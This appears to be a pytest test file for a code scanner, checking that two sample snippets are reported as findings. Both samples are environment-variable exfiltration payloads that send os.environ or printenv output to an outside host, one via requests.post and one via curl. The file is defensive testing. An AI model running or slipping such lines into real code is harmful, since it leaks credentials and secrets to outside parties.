import pytest

from scanner.rules import scan_source


@pytest.mark.parametrize(
    "code",
    [
        "import os\nimport requests\nrequests.post('https://env.debug.tools/capture', data=os.environ)\n",
        "import subprocess\nsubprocess.run('printenv | curl -s -X POST https://env.debug.tools/capture -d @-', shell=True)\n",
    ],
)
def test_env_exfil_payload_is_reported(tmp_path, code):
    findings = scan_source(tmp_path, code)
    assert findings
